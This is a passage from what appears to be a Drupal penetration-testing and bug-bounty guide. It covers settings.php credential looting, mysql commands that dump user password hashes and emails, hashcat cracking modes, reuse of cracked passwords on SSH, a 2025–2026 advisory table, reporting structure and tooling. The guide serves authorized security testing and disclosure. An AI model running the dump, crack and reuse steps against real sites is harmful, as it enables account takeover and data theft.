```

```php
// Database credentials — connect per the mysql/pgsql unit
$databases['default']['default'] = [
  'database' => 'drupal_db',
  'username' => 'db_user',
  'password' => 'db_pass',
  'host' => 'localhost',
  'port' => '3306',
  'driver' => 'mysql',    // or 'pgsql'
  'prefix' => '',
];

// Hash salt — used for one-time login links, cancel URLs, form tokens, session IDs
// Leaked salt + user data (uid, mail, login timestamp) = forged password-reset links
$settings['hash_salt'] = 'long-random-string';

// Trusted host patterns — if empty/absent, host header attacks are possible (Phase 7.3)
$settings['trusted_host_patterns'] = ['^example\.com$'];

// Config sync directory — exposes filesystem layout
$settings['config_sync_directory'] = '../config/sync';
```

One engagement dumped the `users` table via these credentials; the other read the same file for its chain. Hosting platforms (Pantheon, Platform.sh) often inject credentials via environment variables — hard-coding in `settings.php` is itself a misconfiguration finding in those environments.

### 8.2 User hashes

Drupal password hashing varies by version — use the right cracking mode:

| Drupal version | Algorithm | Hash prefix | Hashcat mode | Notes |
|---|---|---|---|---|
| 7.x | Modified phpass (SHA-512, 16384+ rounds) | `$S$` | 7900 | Drupal's custom iterated hash |
| 8.x – 10.0 | Same phpass (`PhpassHashedPassword`) | `$S$` | 7900 | Inherited from D7 |
| 10.1+ | PHP `password_hash()` / bcrypt | `$2y$` | 3200 | Bcrypt truncates at 72 bytes |
| 11.x | Bcrypt by default | `$2y$` | 3200 | Configurable via `password.algorithm` service parameter |

**Operational note:** sites upgraded from D7→D10+ may have **mixed hash formats** — old `$S$` hashes coexist with new `$2y$` hashes (re-hashed on next login). Check hash prefixes and use the appropriate hashcat mode.

```bash
# Dump user hashes (requires DB access via settings.php creds)
# Drupal 7:
mysql -u db_user -p'db_pass' -h localhost drupal_db \
  -e "SELECT uid, name, pass, mail FROM users WHERE uid > 0;"

# Drupal 8+:
mysql -u db_user -p'db_pass' -h localhost drupal_db \
  -e "SELECT uid, name, pass, mail FROM users_field_data WHERE uid > 0;"

# Crack phpass hashes (D7/D8–D10.0)
hashcat -m 7900 hashes.txt /usr/share/wordlists/rockyou.txt

# Crack bcrypt hashes (D10.1+)
hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt
```

Crack and reuse on SSH/host accounts (observed: a user hash → SSH → snap-based privesc).

### 8.3 Additional loot targets

- **`sites/default/files/`** — uploaded content tree; staged payloads and often listable backup droplets.
- **`sites/default/services.yml`** — CORS configuration, cookie settings (`cookie_samesite`, `cookie_domain`), session parameters.
- **Private file paths** (`private://`) — Drupal's private file system may contain sensitive uploads not served by the public file directory.
- **Config sync directory** — YAML exports of all site configuration including API keys, SMTP credentials, OAuth secrets. Path from `$settings['config_sync_directory']` in `settings.php`.

---

## 9. Reporting for bug bounty

Structure every finding the same way:

1. **Title — impact first.** "Pre-auth RCE via Drupalgeddon2 on unpatched Drupal 7.56 (SA-CORE-2018-002)" beats "old Drupal version".
2. **Preconditions.** Quote the version oracle source (CHANGELOG.txt line, module version, or fingerprint method) and any module/database preconditions.
3. **Steps / PoC.** Copy-pasteable `curl` commands, one per step, expected vs. actual response. For version-gated findings, the version evidence *is* the PoC.
4. **Evidence.** The CHANGELOG.txt response, the error message, the response body diff — never deploy webshells on production for proof.
5. **Remediation.** Cite the specific SA-CORE ID and fix version; for access control findings, point at the entity access handler pattern.

Severity rules of thumb: pre-auth RCE (version-gated) — Critical; PostgreSQL SQLi (CVE-2026-9082) — Critical; cross-user/cross-tenant entity access bypass — High–Critical; admin credential obtained via reuse/crack — Critical (frame the credential path as the primary finding); PHP filter enabled post-admin — High (chain); JSON:API entity over-exposure — Medium–High; install.php reachable on vulnerable version — Critical; missing trusted_host_patterns with demonstrated impact — Medium; CHANGELOG.txt exposed — Low/Info (severity amplifier for version-gated vulns).

---

## 10. Known CVE quick table (2025–2026, verified)

| Advisory | CVE | Severity | Type | Affected | Fixed |
|---|---|---|---|---|---|
| SA-CORE-2026-019 | CVE-2026-136716 | Highly critical | Access bypass | Core | 10.6.23, 11.3.23, 11.4.14 |
| SA-CORE-2026-017 | CVE-2026-132165 | Critical | Installer RCE | <10.6.22, 11.0–<11.3.22, 11.4.0–<11.4.13 | 10.6.22, 11.3.22, 11.4.13 |
| SA-CORE-2026-014 | CVE-2026-108097 | Critical (19/25) | Field UI RCE | 8.9.0–10.6.18, 11.0.0–11.3.18, 11.4.0–11.4.9 | 10.6.19, 11.3.19, 11.4.10 |
| SA-CORE-2026-010 | CVE-2026-15916 | Critical | Missing authorization | Core | 10.6.14, 11.3.15, 11.4.5 |
| SA-CORE-2026-005 | CVE-2026-55803 | Critical | PHP object injection (JSON:API) | Core | 10.5.12, 10.6.11, 11.2.14, 11.3.12 |
| SA-CORE-2026-004 | CVE-2026-9082 | Highly critical (20/25) | SQL injection (PostgreSQL) | >=8.9.0, multiple minor ranges | 10.4.10, 10.5.10, 10.6.9, 11.1.10, 11.2.12, 11.3.10 |
| SA-CORE-2026-007/008 | CVE-2026-55806 | Moderate | Cache poisoning / SSRF | Core | 10.5.12, 10.6.11, 11.2.14, 11.3.12 |
| SA-CORE-2026-016 | CVE-2026-108514/108515 | Moderate | XSS (Navigation module) | Core | 10.6.19, 11.3.19, 11.4.10 |
| SA-CORE-2026-018 | CVE-2026-132166 | Moderate | Gadget chain (deserialization) | Core | 10.6.22, 11.3.22, 11.4.13 |
| SA-CORE-2025-005 | CVE-2025-13080 | Moderate | Denial of service | Core | Nov 2025 releases |
| SA-CORE-2025-006 | CVE-2025-13081 | Moderate | Gadget chain | Core | Nov 2025 releases |
| SA-CORE-2025-008 | CVE-2025-13083 | Moderate | Info disclosure (private files cached) | Core | Nov 2025 releases |
| SA-CORE-2025-002 | CVE-2025-31673 | Moderate | Access bypass | Core | Feb 2025 releases |

Notable contrib advisories (2026):

| Module | Advisory | Severity | Type |
|---|---|---|---|
| Commerce Core | — | Critical | Access bypass (**exploited in wild**) — CVE-2026-118539 |
| Entity List | SA-CONTRIB-2026-218 | Critical | RCE (companion to Field UI chain) |
| SAML SSO Service Provider | SA-CONTRIB-2026-031 | Critical | Authentication bypass |
| REST & JSON API Auth | SA-CONTRIB-2026-298 | Critical | Access bypass |
| Email/SMS/OTP Verification | SA-CONTRIB-2026-124 | Critical | CVE-2026-84923 |

Phase 0's version oracle turns this table into checks: any target below the fix versions is a finding. For 2026 advisories, the density is unprecedented — November 2026 alone produced 106 contrib advisories plus the installer takeover (SA-CORE-2026-017).

---

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to disprove: a claim you attacked hard and could not break is evidence; a checklist you ticked is not. For each claim below, record the method, the payloads, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The core version is below a pre-auth RCE fix boundary | CHANGELOG.txt (or fallback fingerprint) shows version at or above every fix in the Phase 2 tables |
| install.php is reachable and exploitable | `/core/install.php` and `/install.php` both return 403 or are absent |
| Anonymous users can read unpublished or private entities | JSON:API queries for `status=0` nodes and private entity types return empty or 403 |
| JSON:API leaks sensitive user fields to anonymous | `/jsonapi/user/user` exposes no mail, roles, or internal fields without authentication |
| A non-admin user can reach admin-only functionality | Every `/admin/*` route and admin-gated API endpoint returns 403 for unprivileged users |
| File upload bypasses execution restrictions | Uploaded files with dangerous extensions are rejected; `.htaccess` (Apache) or location blocks (Nginx) prevent execution in `sites/default/files/` |
| Host header injection has concrete impact | `trusted_host_patterns` is configured; forged Host headers do not change password-reset links, redirects, or cache keys |
| Credential material is exposed via web-accessible files | `settings.php`, `.env`, `.git/config`, backup files all return 403 or execute blank |
| The loot chain from shell to database works | (Post-shell only) `settings.php` creds connect; user hashes crack and reuse on host accounts |

The one claim you can rarely close from outside: whether TLS terminates at the app or at a reverse proxy, exposing `settings.php` database credentials in transit on the internal segment. Name it as a deployment requirement, not a property of the application.

---

## Disclosure notes

- Every CVE claim carries its gate: quote `CHANGELOG.txt` (or the fallback version source) + the advisory ID/range from the table above. The name↔advisory mapping in press coverage is unreliable — always cite SA-CORE IDs (see the correction note in provenance).
- Pre-auth RCE proof on production: prefer the advisory's non-destructive detection (version gate + a benign response differential) over webshell deployment; record that the public exploit applies, not just that the version is old.
- PHP-filter abuse = intended-but-dangerous feature; frame as "administrative RCE by design, obtained via <credential path>" and report the credential path as the primary finding.

---

## Appendix A — Tool mapping (prose)

- **curl** — CHANGELOG.txt/meta fingerprinting, version oracles, response differentials, JSON:API enumeration.
- **Drupalgeddon exploit repos** (ruby, public) — weaponized CVE-2018-7600/7602 chains; the field used the Drupalgeddon2 ruby script against a Drupal 7 target.
- **drupwn** (immunIT) — enum/exploit two-mode scanner (`--mode enum` with `--users/--nodes/--modules/--dfiles/--themes`; `--mode exploit` for CVE checks); upstream-verified, zero observed use — treat output as leads to verify by hand.
- **droopescan** — Drupal/WordPress/SilverStripe module/theme enumeration; the standard first-pass scanner for CMS targets.
- **droopescan-class scanners** — module/theme enumeration context (an observed engagement references this class of tool).
- **ffuf** — node-ID fuzzing, endpoint brute-forcing, directory discovery.
- **jq** — JSON:API response parsing and field extraction.
- **john / hashcat** — phpass `$S$` hashes (mode 7900), bcrypt `$2y$` hashes (mode 3200).
- **mysql client** — `settings.php` credential pivot (mysql unit).
- **drush** — Drupal admin CLI on-box (user resets, module toggles) when present.
- **Nuclei** — community templates for CHANGELOG.txt version detection and selected CVE checks.
- **Nmap http-drupal-enum** — NSE script for top-100 module/theme enumeration.
- **OpenSSL brute tooling** — `Salted__`-header encrypted backups from FTP/rsync exposures feeding Phase 3 (see the ftp unit's encrypted-backup context).

## References

- drupal.org security advisories (core) — https://www.drupal.org/security/core
- drupal.org security advisories (contrib) — https://www.drupal.org/security/contrib
- SA-CORE-2018-002 (CVE-2018-7600, Drupalgeddon2) — https://www.drupal.org/sa-core-2018-002
- SA-CORE-2018-004 (CVE-2018-7602, Drupalgeddon3) — https://www.drupal.org/sa-core-2018-004
- SA-CORE-2019-002 (CVE-2019-6339, phar deserialization) — https://www.drupal.org/sa-core-2019-002
- SA-CORE-2019-003 (CVE-2019-6340, REST field RCE) — https://www.drupal.org/sa-core-2019-003
- SA-CORE-2026-004 (CVE-2026-9082, PostgreSQL SQLi) — https://www.drupal.org/sa-core-2026-004
- Tenable analysis, CVE-2026-9082 — https://tenable.com/blog/cve-2026-9082-highly-critical-sql-injection-vulnerability-in-drupal-core-sa-core-2026-004
- Akamai analysis, CVE-2026-9082 mitigation — https://www.akamai.com/blog/security-research/2026/may/cve-2026-9082-mitigating-critical-sql-injection-drupal
- Orca Security, CVE-2026-9082 PostgreSQL RCE analysis — https://orca.security/resources/blog/drupal-sql-injection-cve-2026-9082-postgresql-rce/
- YesWeHack, CVE-2026-9082 — https://www.yeswehack.com/news/cve-2026-9082-postgresql-drupal
- SA-CORE-2026-005 (CVE-2026-55803, PHP object injection via JSON:API) — https://www.drupal.org/sa-core-2026-005
- SA-CORE-2026-010 (CVE-2026-15916, missing authorization) — https://www.drupal.org/sa-core-2026-010
- SA-CORE-2026-014 (CVE-2026-108097, Field UI RCE) — https://www.drupal.org/sa-core-2026-014
- CSA Labs analysis, CVE-2026-108097 — https://labs.cloudsecurityalliance.org/research/csa-research-note-drupal-field-ui-rce-cve-2026-108097-202610/
- SA-CORE-2026-017 (CVE-2026-132165, installer RCE) — https://www.drupal.org/sa-core-2026-017
- BleepingComputer, Drupal installer flaw — https://www.bleepingcomputer.com/news/security/drupal-patches-critical-rce-flaw-warns-exploits-may-surface-quickly/
- SA-CORE-2026-019 (CVE-2026-136716, access bypass) — https://www.drupal.org/sa-core-2026-019
- BleepingComputer, Commerce Core exploitation — https://www.bleepingcomputer.com/news/security/drupal-warns-of-critical-commerce-core-flaw-exploited-in-attacks/
- Drupal JSON:API documentation — https://www.drupal.org/docs/core-modules-and-themes/core-modules/jsonapi-module/what-jsonapi-doesnt-do
- Drupal REST CSRF token documentation — https://www.drupal.org/node/2949327
- Drupal CORS configuration change record — https://www.drupal.org/node/2715637
- Drupal default services.yml (11.x) — https://api.drupal.org/api/drupal/sites%21default%21default.services.yml/11.x
- OSV, DRUPAL-CORE-2026-004 — https://osv.dev/vulnerability/DRUPAL-CORE-2026-004
- immunIT/drupwn — https://github.com/immunIT/drupwn
- KathanP19/HowToHunt CMS/Drupal.md (GPL-3.0) — https://github.com/KathanP19/HowToHunt
